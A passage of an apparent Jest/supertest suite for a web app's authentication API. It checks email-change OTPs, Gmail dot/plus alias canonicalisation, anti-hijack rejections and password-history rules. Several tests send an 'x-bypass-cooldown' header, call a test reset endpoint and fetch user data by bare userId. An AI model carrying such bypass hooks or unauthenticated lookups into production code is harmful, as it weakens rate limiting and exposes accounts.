        const postLogNew4 = await request(server).post('/api/auth/login').send({ identifier: e2, password: pwd });
        expect(postLogNew4.status).toBe(200);

        // 3. Browser 2 Accounts List attempts to create/sync a sub-account hijacking e2 -> server strictly refuses to claim e2
        await request(server).post('/api/sync/accounts').send({
          userId: b2OwnerId,
          accounts: [
            { id: b2SubId, name: 'Hijacker Sub', username: b2SubUser, email: e2, password: 'HijackPass999!', mode: 'ONLINE', emailVerified: false },
          ],
        });
        const b2OwnerList = await request(server).post('/api/sync/get-accounts').send({ userId: b2OwnerId });
        expect(b2OwnerList.status).toBe(200);
        expect((b2OwnerList.body.accounts || []).some((a: any) => String(a.email || '').toLowerCase() === e2.toLowerCase())).toBe(false);

        const verifyOwnerIsStillOnlineUser = await request(server).post('/api/auth/login').send({ identifier: e2, password: pwd });
        expect(verifyOwnerIsStillOnlineUser.status).toBe(200);
        expect(verifyOwnerIsStillOnlineUser.body.user.username).toBe(onlineUser);

        // Browser 2 sub-account created legitimately with its own email then attempts email change to e2 -> MUST be rejected with 409 Conflict
        const b2CleanEmail = `arbitrary_${sfx}@gmail.com`;
        const syncB2Clean = await request(server).post('/api/sync/accounts').send({
          userId: b2OwnerId,
          accounts: [
            { id: b2SubId, name: 'Hijacker Sub', username: b2SubUser, email: b2CleanEmail, password: 'HijackPass999!', mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(syncB2Clean.status).toBe(200);
        const sendHijack = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: b2SubId,
          currentEmail: b2CleanEmail,
          newEmail: e2,
          username: b2SubUser,
          currentPassword: 'HijackPass999!',
          isUnverified: true,
        });
        expect(sendHijack.status).toBe(409);
        expect(sendHijack.body.success).toBe(false);

        // 4. Browser 2 checks availability for e2 -> emailTaken: true
        const check2 = await request(server).post('/api/auth/check-availability').send({
          email: e2,
          username: b2SubUser,
        });
        expect(check2.status).toBe(200);
        expect(check2.body.emailTaken).toBe(true);

        // 5. Browser 2 tries to register-init with e2 -> 409 Conflict
        const regInitHijack = await request(server).post('/api/auth/register-init').send({
          username: b2SubUser,
          email: e2,
          password: pwd,
          name: 'Hijacker Sub',
        });
        expect(regInitHijack.status).toBe(409);
      });
    });

    describe('Invariant 9: Deep Edge-Cases Across Email Change (Username Continuity, Case-Insensitivity, Logout & Incomplete OTP)', () => {
      const pwd = 'TestPass#123!2026';

      it('Edge-Case 1 (Username Continuity Across Both Origins): Login with username before & after email change reflects authoritative updated email', async () => {
        const sfx = `${Date.now().toString().slice(-6)}9e1`;
        const onUser = `inv9_on_${sfx}`;
        const onEmail1 = `inv9_on_1_${sfx}@gmail.com`;
        const onEmail2 = `inv9_on_2_${sfx}@gmail.com`;

        // 1. Online origin (New Registration)
        const onReg = await request(server).post('/api/auth/register-init').send({ username: onUser, email: onEmail1, password: pwd, name: 'Online 9' });
        expect([200, 201]).toContain(onReg.status);
        const onId = onReg.body.user.id;

        // Login with username BEFORE change
        const preOnLog = await request(server).post('/api/auth/login').send({ identifier: onUser, password: pwd });
        expect(preOnLog.status).toBe(200);
        expect(preOnLog.body.user.email.toLowerCase()).toBe(onEmail1.toLowerCase());

        // Change email to onEmail2
        const onOtpReq = await request(server).post('/api/auth/send-email-change-otp').send({ userId: onId, currentEmail: onEmail1, newEmail: onEmail2, username: onUser, isUnverified: true });
        const onOtp = (await fetchTestOtp(onEmail2, onOtpReq.body?.code)) || (await fetchTestOtp(onEmail1));
        await request(server).post('/api/auth/verify-email-change').send({ userId: onId, otp: onOtp, currentEmail: onEmail1, newEmail: onEmail2, username: onUser });

        // Login with username AFTER change -> MUST SUCCEED (200) and return NEW email 2!
        const postOnLog = await request(server).post('/api/auth/login').send({ identifier: onUser, password: pwd });
        expect(postOnLog.status).toBe(200);
        expect(postOnLog.body.user.email.toLowerCase()).toBe(onEmail2.toLowerCase());

        // 2. Accounts List origin (Sub-Account)
        const subUser = `inv9_sub_${sfx}`;
        const subId = `acc_inv9_sub_${sfx}`;
        const subEmail1 = `inv9_sub_1_${sfx}@gmail.com`;
        const subEmail2 = `inv9_sub_2_${sfx}@gmail.com`;

        await request(server).post('/api/sync/accounts').send({
          userId: `owner_inv9_${sfx}`,
          accounts: [{ id: subId, name: 'Sub 9', username: subUser, email: subEmail1, password: pwd, mode: 'ONLINE' }],
        });

        const preSubLog = await request(server).post('/api/auth/login').send({ identifier: subUser, password: pwd });
        expect(preSubLog.status).toBe(200);

        // Sub changes email to subEmail2 via OTP verification
        const subOtpReq = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subId,
          currentEmail: subEmail1,
          newEmail: subEmail2,
          username: subUser,
          currentPassword: pwd,
          isUnverified: true,
        });
        expect(subOtpReq.status).toBe(200);
        const subOtpCode = await fetchTestOtp(subEmail2, subOtpReq.body?.code);
        const subOtpVer = await request(server).post('/api/auth/verify-email-change').send({
          userId: subId,
          otp: subOtpCode,
          currentEmail: subEmail1,
          newEmail: subEmail2,
          username: subUser,
        });
        expect(subOtpVer.status).toBe(200);

        // Login with sub username AFTER change -> MUST SUCCEED (200) and return NEW subEmail2
        const postSubLog = await request(server).post('/api/auth/login').send({ identifier: subUser, password: pwd });
        expect(postSubLog.status).toBe(200);
        expect(postSubLog.body.user.email.toLowerCase()).toBe(subEmail2.toLowerCase());
      });

      it('Edge-Case 2 (Case-Insensitivity & Canonical Protection across Both Origins & 4 Ways): Mixed-case email change is protected against case and dot collisions in Browser 2', async () => {
        const sfx = `${Date.now().toString().slice(-6)}9e2`;
        const pwd = 'TestPass#123!2026';

        // Part A: Online Account Origin (changes to mixed case email)
        const userA = `inv9_case_on_${sfx}`;
        const email1A = `inv9_case_on1_${sfx}@gmail.com`;
        const mixedEmailA = `Inv9.On.Mixed.${sfx}@Gmail.com`;
        const lowerEmailA = `inv9.on.mixed.${sfx}@gmail.com`;
        const noDotsEmailA = `inv9onmixed${sfx}@gmail.com`;

        const regA = await request(server).post('/api/auth/register-init').send({ username: userA, email: email1A, password: pwd, name: 'Case Online User' });
        const uidA = regA.body.user.id;

        const otpReqA = await request(server).post('/api/auth/send-email-change-otp').send({ userId: uidA, currentEmail: email1A, newEmail: mixedEmailA, username: userA, isUnverified: true });
        const otpA = (await fetchTestOtp(mixedEmailA, otpReqA.body?.code)) || (await fetchTestOtp(email1A));
        await request(server).post('/api/auth/verify-email-change').send({ userId: uidA, otp: otpA, currentEmail: email1A, newEmail: mixedEmailA, username: userA });

        // Login with lowercase & uppercase versions -> 200 OK
        const lowerLogA = await request(server).post('/api/auth/login').send({ identifier: lowerEmailA, password: pwd });
        expect(lowerLogA.status).toBe(200);
        const upperLogA = await request(server).post('/api/auth/login').send({ identifier: mixedEmailA.toUpperCase(), password: pwd });
        expect(upperLogA.status).toBe(200);

        // Browser 2 (Way 1: Online ➔ Online) tries uppercase & dots variations -> 409 Conflict
        const regCaseDupA = await request(server).post('/api/auth/register-init').send({
          username: `b2_on_case_${sfx}`,
          email: mixedEmailA.toUpperCase(),
          password: pwd,
          name: 'Case Online Impersonator',
        });
        expect(regCaseDupA.status).toBe(409);

        const regDotsDupA = await request(server).post('/api/auth/register-init').send({
          username: `b2_on_dots_${sfx}`,
          email: noDotsEmailA,
          password: pwd,
          name: 'Dots Online Impersonator',
        });
        expect(regDotsDupA.status).toBe(409);

        // Browser 2 (Way 4: Online ➔ Sub-Account) tries to hijack uppercase email in accounts list -> 409 Conflict
        const regSubHijackA = await request(server).post('/api/auth/register-init').send({
          username: `b2_sub_h_${sfx}`,
          email: mixedEmailA.toUpperCase(),
          password: pwd,
          name: 'Sub Hijack User',
        });
        expect(regSubHijackA.status).toBe(409);

        // Part B: Accounts List Sub-Account Origin (changes to mixed case email)
        const subUserB = `inv9_case_sub_${sfx}`;
        const subIdB = `acc_inv9_sub_case_${sfx}`;
        const subEmail1B = `inv9_case_sub1_${sfx}@gmail.com`;
        const mixedEmailB = `Inv9.Sub.Mixed.${sfx}@Gmail.com`;
        const lowerEmailB = `inv9.sub.mixed.${sfx}@gmail.com`;
        const noDotsEmailB = `inv9submixed${sfx}@gmail.com`;

        await request(server).post('/api/sync/accounts').send({
          userId: `owner_inv9_b_${sfx}`,
          accounts: [{ id: subIdB, name: 'Sub Case B', username: subUserB, email: subEmail1B, password: pwd, mode: 'ONLINE' }],
        });

        // Sub changes to mixedEmailB via OTP verification
        const otpReqB = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subIdB,
          currentEmail: subEmail1B,
          newEmail: mixedEmailB,
          username: subUserB,
          currentPassword: pwd,
          isUnverified: true,
        });
        expect(otpReqB.status).toBe(200);
        const otpCodeB = await fetchTestOtp(mixedEmailB, otpReqB.body?.code);
        const verOtpB = await request(server).post('/api/auth/verify-email-change').send({
          userId: subIdB,
          otp: otpCodeB,
          currentEmail: subEmail1B,
          newEmail: mixedEmailB,
          username: subUserB,
        });
        expect(verOtpB.status).toBe(200);

        // Sub logins with lowercase and uppercase -> 200 OK
        const lowerLogB = await request(server).post('/api/auth/login').send({ identifier: lowerEmailB, password: pwd });
        expect(lowerLogB.status).toBe(200);
        const upperLogB = await request(server).post('/api/auth/login').send({ identifier: mixedEmailB.toUpperCase(), password: pwd });
        expect(upperLogB.status).toBe(200);

        // Browser 2 (Way 3: Sub-Account ➔ Online) tries uppercase & dots variations via Online Reg -> 409 Conflict
        const regCaseDupB = await request(server).post('/api/auth/register-init').send({
          username: `b2_sub_case_${sfx}`,
          email: mixedEmailB.toUpperCase(),
          password: pwd,
          name: 'Case Sub Impersonator',
        });
        expect(regCaseDupB.status).toBe(409);

        const regDotsDupB = await request(server).post('/api/auth/register-init').send({
          username: `b2_sub_dots_${sfx}`,
          email: noDotsEmailB,
          password: pwd,
          name: 'Dots Sub Impersonator',
        });
        expect(regDotsDupB.status).toBe(409);
      });

      it('Edge-Case 3 (Incomplete / Abandoned OTP Flow across Both Origins): Requesting OTP without completing verification preserves existing email and login capabilities', async () => {
        const sfx = `${Date.now().toString().slice(-6)}9e3`;
        const pwd = 'TestPass#123!2026';

        // Part A: Online Origin (New Registration)
        const onUser = `inv9_ab_on_${sfx}`;
        const onEmail1 = `inv9_ab_on1_${sfx}@gmail.com`;
        const onEmail2 = `inv9_ab_on2_${sfx}@gmail.com`;

        const onReg = await request(server).post('/api/auth/register-init').send({ username: onUser, email: onEmail1, password: pwd, name: 'Abandon Online User' });
        const onUid = onReg.body.user.id;

        // User requests change OTP to onEmail2, but walks away / never verifies it
        await request(server).post('/api/auth/send-email-change-otp').send({
          userId: onUid,
          currentEmail: onEmail1,
          newEmail: onEmail2,
          username: onUser,
          isUnverified: true,
        });

        // Online user logs in again -> MUST succeed with Email 1 (HTTP 200)
        const onLogCurrent = await request(server).post('/api/auth/login').send({ identifier: onEmail1, password: pwd });
        expect(onLogCurrent.status).toBe(200);
        expect(onLogCurrent.body.user.email.toLowerCase()).toBe(onEmail1.toLowerCase());

        // Unverified target email 2 cannot be logged into
        const onLogTarget = await request(server).post('/api/auth/login').send({ identifier: onEmail2, password: pwd });
        expect(onLogTarget.status).toBe(401);

        // Part B: Accounts List Sub-Account Origin
        const subUser = `inv9_ab_sub_${sfx}`;
        const subId = `acc_inv9_sub_ab_${sfx}`;
        const subEmail1 = `inv9_ab_sub1_${sfx}@gmail.com`;
        const subEmail2 = `inv9_ab_sub2_${sfx}@gmail.com`;

        await request(server).post('/api/sync/accounts').send({
          userId: `owner_inv9_ab_${sfx}`,
          accounts: [{ id: subId, name: 'Abandon Sub User', username: subUser, email: subEmail1, password: pwd, mode: 'ONLINE' }],
        });

        // Sub requests change OTP to subEmail2, but walks away / never verifies it
        await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subId,
          currentEmail: subEmail1,
          newEmail: subEmail2,
          username: subUser,
          isUnverified: true,
        });

        // Sub user logs in again -> MUST succeed with Email 1 (HTTP 200)
        const subLogCurrent = await request(server).post('/api/auth/login').send({ identifier: subEmail1, password: pwd });
        expect(subLogCurrent.status).toBe(200);
        expect(subLogCurrent.body.user.email.toLowerCase()).toBe(subEmail1.toLowerCase());

        // Unverified target subEmail2 cannot be logged into
        const subLogTarget = await request(server).post('/api/auth/login').send({ identifier: subEmail2, password: pwd });
        expect(subLogTarget.status).toBe(401);
      });
    });

    describe('23. The 7 Gmail Canonical, Dot-Trick, Plus-Addressing & Anti-Hijack Invariants Suite', () => {
      const pwd = 'TestPass#123!2026';

      // 1. The Gmail Dot Trick & Plus Addressing Collision
      it('Scenario 1: Prevents duplicate registration & alias hijacking via dot trick and plus tags, and rejects self-change to dot variant with HTTP 400', async () => {
        const sfx = `${Date.now().toString().slice(-6)}sc1`;
        const userA = `user_a_${sfx}`;
        const emailA = `ahmad.ali.${sfx}@gmail.com`;
        const emailNoDot = `ahmadali${sfx}@gmail.com`;
        const emailWithPlus = `ahmad.ali.${sfx}+fairshare@gmail.com`;

        // Register Account 1 with dotted email
        const regA = await request(server).post('/api/auth/register-init').send({
          username: userA,
          email: emailA,
          password: pwd,
          name: 'Ahmad Ali',
        });
        expect([200, 201]).toContain(regA.status);
        const uidA = regA.body.user.id;

        // Account 2 attempts to register with dotless variant -> HTTP 409 Conflict
        const regB1 = await request(server).post('/api/auth/register-init').send({
          username: `user_b1_${sfx}`,
          email: emailNoDot,
          password: pwd,
          name: 'Impersonator Dotless',
        });
        expect(regB1.status).toBe(409);

        // Account 2 attempts to register with plus-tag variant -> HTTP 409 Conflict
        const regB2 = await request(server).post('/api/auth/register-init').send({
          username: `user_b2_${sfx}`,
          email: emailWithPlus,
          password: pwd,
          name: 'Impersonator Plus',
        });
        expect(regB2.status).toBe(409);

        // Account 1 attempts to change their email to dotless variant -> HTTP 400 Identical Email
        const selfChangeDot = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidA,
          currentEmail: emailA,
          newEmail: emailNoDot,
          username: userA,
        });
        expect(selfChangeDot.status).toBe(400);
        expect(selfChangeDot.body.error).toContain('مطابق تماماً');

        // Account 1 attempts to change their email to plus-tag variant -> HTTP 400 Identical Email
        const selfChangePlus = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidA,
          currentEmail: emailA,
          newEmail: emailWithPlus,
          username: userA,
        });
        expect(selfChangePlus.status).toBe(400);
        expect(selfChangePlus.body.error).toContain('مطابق تماماً');
      });

      // 2. Pending OTP Hijacking across Dot Variants
      it('Scenario 2: Pending OTP Lock (15 min) shields all dot variants of target Gmail from being hijacked by another user', async () => {
        const sfx = `${Date.now().toString().slice(-6)}sc2`;
        const userA = `user_p2a_${sfx}`;
        const emailInitA = `user_init_${sfx}@gmail.com`;
        const targetNewDotted = `client.new.${sfx}@gmail.com`;
        const targetNewNoDot = `clientnew${sfx}@gmail.com`;

        const regA = await request(server).post('/api/auth/register-init').send({
          username: userA,
          email: emailInitA,
          password: pwd,
          name: 'User P2A',
        });
        const uidA = regA.body.user.id;

        // User A requests email change to client.new@gmail.com -> Generates 15-minute pending lock
        const sendOtpA = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidA,
          currentEmail: emailInitA,
          newEmail: targetNewDotted,
          username: userA,
        });
        expect(sendOtpA.status).toBe(200);

        // While pending, User B tries to register immediately with clientnew@gmail.com -> strictly blocked with 409
        const regB = await request(server).post('/api/auth/register-init').send({
          username: `user_p2b_${sfx}`,
          email: targetNewNoDot,
          password: pwd,
          name: 'Hijacker B',
        });
        expect(regB.status).toBe(409);

        // Also check availability endpoint -> reflects taken
        const checkAvail = await request(server).post('/api/auth/check-availability').send({
          username: `avail_b_${sfx}`,
          email: targetNewNoDot,
        });
        expect(checkAvail.body.emailTaken).toBe(true);
      });

      // 3. Boomerang to a Gmail Dot Variant
      it('Scenario 3: Allows boomerang back to a previously vacated Gmail address using a dotless/different dot variant without collision', async () => {
        const sfx = `${Date.now().toString().slice(-6)}sc3`;
        const userA = `user_sami_${sfx}`;
        const email1 = `sami.karam.${sfx}@gmail.com`;
        const email2 = `sami.work.${sfx}@gmail.com`;
        const emailBoomerangDotless = `samikaram${sfx}@gmail.com`;

        // 1. Initial registration with dotted email
        const regA = await request(server).post('/api/auth/register-init').send({
          username: userA,
          email: email1,
          password: pwd,
          name: 'Sami Karam',
        });
        const uidA = regA.body.user.id;

        // 2. Change email to sami.work@gmail.com
        const sendOtp1 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidA,
          currentEmail: email1,
          newEmail: email2,
          username: userA,
        });
        expect(sendOtp1.status).toBe(200);
        const otp1 = await fetchTestOtp(email2, sendOtp1.body?.code);
        const ver1 = await request(server).post('/api/auth/verify-email-change').send({
          userId: uidA,
          otp: otp1,
          currentEmail: email1,
          newEmail: email2,
          username: userA,
        });
        expect(ver1.status).toBe(200);
        expect(ver1.body.user.email).toBe(email2);

        // 3. Boomerang back to original email using dotless variant (samikaram@gmail.com)
        const sendBoomerang = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidA,
          currentEmail: email2,
          newEmail: emailBoomerangDotless,
          username: userA,
        });
        expect(sendBoomerang.status).toBe(200);
        const otpBoomerang = await fetchTestOtp(emailBoomerangDotless, sendBoomerang.body?.code);
        const verBoomerang = await request(server).post('/api/auth/verify-email-change').send({
          userId: uidA,
          otp: otpBoomerang,
          currentEmail: email2,
          newEmail: emailBoomerangDotless,
          username: userA,
        });
        expect(verBoomerang.status).toBe(200);
        expect(verBoomerang.body.user.email).toBe(emailBoomerangDotless);
      });

      // 4. The Email Swap / Flip-Flop
      it('Scenario 4: Executes a 3-way mutual email swap cycle between two accounts without deadlock', async () => {
        const sfx = `${Date.now().toString().slice(-6)}sc4`;
        const userA = `swap_a_${sfx}`;
        const userB = `swap_b_${sfx}`;
        const emailA = `accounta_${sfx}@gmail.com`;
        const emailB = `accountb_${sfx}@gmail.com`;
        const tempEmail = `temp_swap_${sfx}@gmail.com`;

        // Register Account A and Account B
        const regA = await request(server).post('/api/auth/register-init').send({
          username: userA,
          email: emailA,
          password: pwd,
          name: 'Account A',
        });
        const uidA = regA.body.user.id;

        const regB = await request(server).post('/api/auth/register-init').send({
          username: userB,
          email: emailB,
          password: pwd,
          name: 'Account B',
        });
        const uidB = regB.body.user.id;

        // Step 1: Account A moves to temp@gmail.com -> frees emailA
        const sendOtpA1 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidA,
          currentEmail: emailA,
          newEmail: tempEmail,
          username: userA,
        });
        expect(sendOtpA1.status).toBe(200);
        const otpA1 = await fetchTestOtp(tempEmail, sendOtpA1.body?.code);
        const verA1 = await request(server).post('/api/auth/verify-email-change').send({
          userId: uidA,
          otp: otpA1,
          currentEmail: emailA,
          newEmail: tempEmail,
          username: userA,
        });
        expect(verA1.status).toBe(200);

        // Step 2: Account B moves to freed emailA -> frees emailB
        const sendOtpB = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidB,
          currentEmail: emailB,
          newEmail: emailA,
          username: userB,
        });
        expect(sendOtpB.status).toBe(200);
        const otpB = await fetchTestOtp(emailA, sendOtpB.body?.code);
        const verB = await request(server).post('/api/auth/verify-email-change').send({
          userId: uidB,
          otp: otpB,
          currentEmail: emailB,
          newEmail: emailA,
          username: userB,
        });
        expect(verB.status).toBe(200);
        expect(verB.body.user.email).toBe(emailA);

        // Step 3: Account A moves from temp to freed emailB
        const sendOtpA2 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidA,
          currentEmail: tempEmail,
          newEmail: emailB,
          username: userA,
        });
        expect(sendOtpA2.status).toBe(200);
        const otpA2 = await fetchTestOtp(emailB, sendOtpA2.body?.code);
        const verA2 = await request(server).post('/api/auth/verify-email-change').send({
          userId: uidA,
          otp: otpA2,
          currentEmail: tempEmail,
          newEmail: emailB,
          username: userA,
        });
        expect(verA2.status).toBe(200);
        expect(verA2.body.user.email).toBe(emailB);

        // Verify final swapped ownership
        const meA = await request(server).get(`/api/auth/me?userId=${uidA}`);
        const meB = await request(server).get(`/api/auth/me?userId=${uidB}`);
        expect(meA.body.user.email).toBe(emailB);
        expect(meB.body.user.email).toBe(emailA);
      });

      // 5. European Googlemail Equivalence (@googlemail.com vs @gmail.com)
      it('Scenario 5: Automatically detects @googlemail.com and @gmail.com equivalence and blocks phantom change with HTTP 400 without sending OTP', async () => {
        const sfx = `${Date.now().toString().slice(-6)}sc5`;
        const userA = `user_eu_${sfx}`;
        const emailGmail = `euro.user.${sfx}@gmail.com`;
        const emailGooglemail = `euro.user.${sfx}@googlemail.com`;

        const regA = await request(server).post('/api/auth/register-init').send({
          username: userA,
          email: emailGmail,
          password: pwd,
          name: 'European User',
        });
        const uidA = regA.body.user.id;

        // Attempt to change from @gmail.com to @googlemail.com
        const changeToGooglemail = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: uidA,
          currentEmail: emailGmail,
          newEmail: emailGooglemail,
          username: userA,
        });
        expect(changeToGooglemail.status).toBe(400);
        expect(changeToGooglemail.body.error).toContain('مطابق تماماً');
      });

      // 6. Login & Password Reset using Alternative Dot/Plus Alias
      it('Scenario 6: Recognizes account and allows login and password reset using dotless and plus-tagged variants of registered email', async () => {
        const sfx = `${Date.now().toString().slice(-6)}sc6`;
        const userA = `user_alias_${sfx}`;
        const emailDotted = `john.smith.${sfx}@gmail.com`;
        const emailDotless = `johnsmith${sfx}@gmail.com`;
        const emailPlusTag = `john.smith.${sfx}+finance@gmail.com`;
        const newPassword = 'NewSecret#Pass2026!';

        // Register with dotted email
        const regA = await request(server).post('/api/auth/register-init').send({
          username: userA,
          email: emailDotted,
          password: pwd,
          name: 'John Smith',
        });
        const uidA = regA.body.user.id;

        // Verify account email so password reset via email is permitted
        const verOtpRes = await request(server).post('/api/auth/send-verification-otp').send({ email: emailDotted, userId: uidA });
        const verCode = await fetchTestOtp(emailDotted, verOtpRes.body?.code);
        await request(server).post('/api/auth/confirm-verify-email-otp').send({ email: emailDotted, userId: uidA, otp: verCode });

        // 1. Login with dotless variant succeeds
        const loginDotless = await request(server).post('/api/auth/login').send({
          identifier: emailDotless,
          password: pwd,
        });
        expect(loginDotless.status).toBe(200);

        // 2. Login with plus-tag variant succeeds
        const loginPlus = await request(server).post('/api/auth/login').send({
          identifier: emailPlusTag,
          password: pwd,
        });
        expect(loginPlus.status).toBe(200);

        // 3. Request password reset using dotless email variant
        await request(server).post('/api/test/reset');
        const sendReset = await request(server).post('/api/auth/send-reset-otp').send({
          email: emailDotless,
        });
        expect(sendReset.status).toBe(200);
        const resetOtp = await fetchTestOtp(emailDotted, sendReset.body?.code) || await fetchTestOtp(emailDotless);
        expect(resetOtp).toBeTruthy();

        // 4. Verify password reset using dotless email variant
        const resetConfirm = await request(server).post('/api/auth/reset-password-with-otp').send({
          email: emailDotless,
          otp: resetOtp,
          newPassword,
          confirmPassword: newPassword,
        });
        expect(resetConfirm.status).toBe(200);
        expect(resetConfirm.body.success).toBe(true);

        // 5. Login with original dotted email and new password succeeds
        const loginNewPass = await request(server).post('/api/auth/login').send({
          identifier: emailDotted,
          password: newPassword,
        });
        expect(loginNewPass.status).toBe(200);

        // 5b. Verify old password before reset (P1: pwd) is strictly revoked and fails login (HTTP 401)
        const loginOldFailP1 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
          identifier: emailDotted,
          password: pwd,
        });
        expect(loginOldFailP1.status).toBe(401);

        // Helper to fetch reset OTP for Gmail account
        const fetchResetOtpForAlias = async () => {
          const s = await request(server).post('/api/auth/send-reset-otp').set('x-bypass-cooldown', 'true').send({ email: emailDotless });
          expect(s.status).toBe(200);
          const c = await fetchTestOtp(emailDotted, s.body?.code) || await fetchTestOtp(emailDotless);
          expect(c).toBeTruthy();
          return c;
        };

        // 6. Gmail Password History Enforcement: Reject reusing any of last 3 passwords
        // Attempt to reset back to initial password P1 (pwd) via Gmail OTP -> MUST FAIL (HTTP 400)
        const otpReuseP1 = await fetchResetOtpForAlias();
        const reuseP1Res = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
          email: emailDotless,
          otp: otpReuseP1,
          newPassword: pwd,
          confirmPassword: pwd,
        });
        expect(reuseP1Res.status).toBe(400);
        expect(reuseP1Res.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

        // Attempt to reset to current password P2 (newPassword) -> MUST FAIL (HTTP 400)
        const reuseP2Res = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
          email: emailDotless,
          otp: otpReuseP1,
          newPassword,
          confirmPassword: newPassword,
        });
        expect(reuseP2Res.status).toBe(400);

        // 7. Cycle 2: Reset via Gmail OTP to P3
        const p3Pass = 'P3GmailSecret#2026!';
        const otpP3 = await fetchResetOtpForAlias();
        const resetP3Res = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
          email: emailDotless,
          otp: otpP3,
          newPassword: p3Pass,
          confirmPassword: p3Pass,
        });
        expect(resetP3Res.status).toBe(200);

        const failP2Login = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: newPassword });
        expect(failP2Login.status).toBe(401);
        const succP3Login = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: p3Pass });
        expect(succP3Login.status).toBe(200);

        // Attempt to reset to P2 (in last 3) -> MUST FAIL (HTTP 400)
        const otpReuseP2 = await fetchResetOtpForAlias();
        const reuseP2Attempt = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
          email: emailDotless,
          otp: otpReuseP2,
          newPassword,
          confirmPassword: newPassword,
        });
        expect(reuseP2Attempt.status).toBe(400);
        expect(reuseP2Attempt.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

        // 8. Cycle 3: Reset via Gmail OTP to P4 (now history is [P2, P3, P4]; P1 is pushed out)
        const p4Pass = 'P4GmailSecret#2026!';
        const otpP4 = await fetchResetOtpForAlias();
        const resetP4Res = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
          email: emailDotless,
          otp: otpP4,
          newPassword: p4Pass,
          confirmPassword: p4Pass,
        });
        expect(resetP4Res.status).toBe(200);

        const failP3Login = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: p3Pass });
        expect(failP3Login.status).toBe(401);
        const succP4Login = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: p4Pass });
        expect(succP4Login.status).toBe(200);

        // 9. Cycle 4: Reset back to initial password P1 (pwd) via Gmail OTP -> MUST SUCCEED (HTTP 200) after 4 changes!
        const otpP1Cycle4 = await fetchResetOtpForAlias();
        const resetBackToP1 = await request(server).post('/api/auth/reset-password-with-otp').set('x-bypass-cooldown', 'true').send({
          email: emailDotless,
          otp: otpP1Cycle4,
          newPassword: pwd,
          confirmPassword: pwd,
        });
        expect(resetBackToP1.status).toBe(200);
        expect(resetBackToP1.body.success).toBe(true);

        // Old P4 fails login
        const failP4Login = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: p4Pass });
        expect(failP4Login.status).toBe(401);

        // Resurrected initial password P1 logs in successfully
        const succP1Resurrected = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pwd });
        expect(succP1Resurrected.status).toBe(200);

        // 10. Gmail Direct Password Change via Old Password (/api/auth/change-password):
        // Enforce 3-password history guard (rejection of last 3 passwords) and acceptance of 1st password on 4th cycle rotation:
        // Current password is pwd (P1).
        // Cycle 1: Direct change to P_Chg2
        const pChg2 = 'PChg2#GmailSecret2026!';
        const chg2Res = await request(server).post('/api/auth/change-password').set('x-bypass-cooldown', 'true').send({
          userId: uidA,
          username: userA,
          email: emailDotted,
          oldPassword: pwd,
          newPassword: pChg2,
          confirmPassword: pChg2,
        });
        expect(chg2Res.status).toBe(200);
        // Login: Old pwd rejected (401), new pChg2 accepted (200)
        const failChgOldP1 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pwd });
        expect(failChgOldP1.status).toBe(401);
        const succChgNewP2 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pChg2 });
        expect(succChgNewP2.status).toBe(200);

        // Attempting to reuse initial password pwd (in last 3) -> rejected (400)
        const reuseChgP1Attempt = await request(server).post('/api/auth/change-password').set('x-bypass-cooldown', 'true').send({
          userId: uidA,
          username: userA,
          email: emailDotted,
          oldPassword: pChg2,
          newPassword: pwd,
          confirmPassword: pwd,
        });
        expect(reuseChgP1Attempt.status).toBe(400);
        expect(reuseChgP1Attempt.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

        // Cycle 2: Direct change to P_Chg3
        const pChg3 = 'PChg3#GmailSecret2026!';
        const chg3Res = await request(server).post('/api/auth/change-password').set('x-bypass-cooldown', 'true').send({
          userId: uidA,
          username: userA,
          email: emailDotted,
          oldPassword: pChg2,
          newPassword: pChg3,
          confirmPassword: pChg3,
        });
        expect(chg3Res.status).toBe(200);
        const failChgOldP2 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pChg2 });
        expect(failChgOldP2.status).toBe(401);
        const succChgNewP3 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pChg3 });
        expect(succChgNewP3.status).toBe(200);

        // Attempting to reuse pChg2 (in last 3) -> rejected (400)
        const reuseChgP2Attempt = await request(server).post('/api/auth/change-password').set('x-bypass-cooldown', 'true').send({
          userId: uidA,
          username: userA,
          email: emailDotted,
          oldPassword: pChg3,
          newPassword: pChg2,
          confirmPassword: pChg2,
        });
        expect(reuseChgP2Attempt.status).toBe(400);
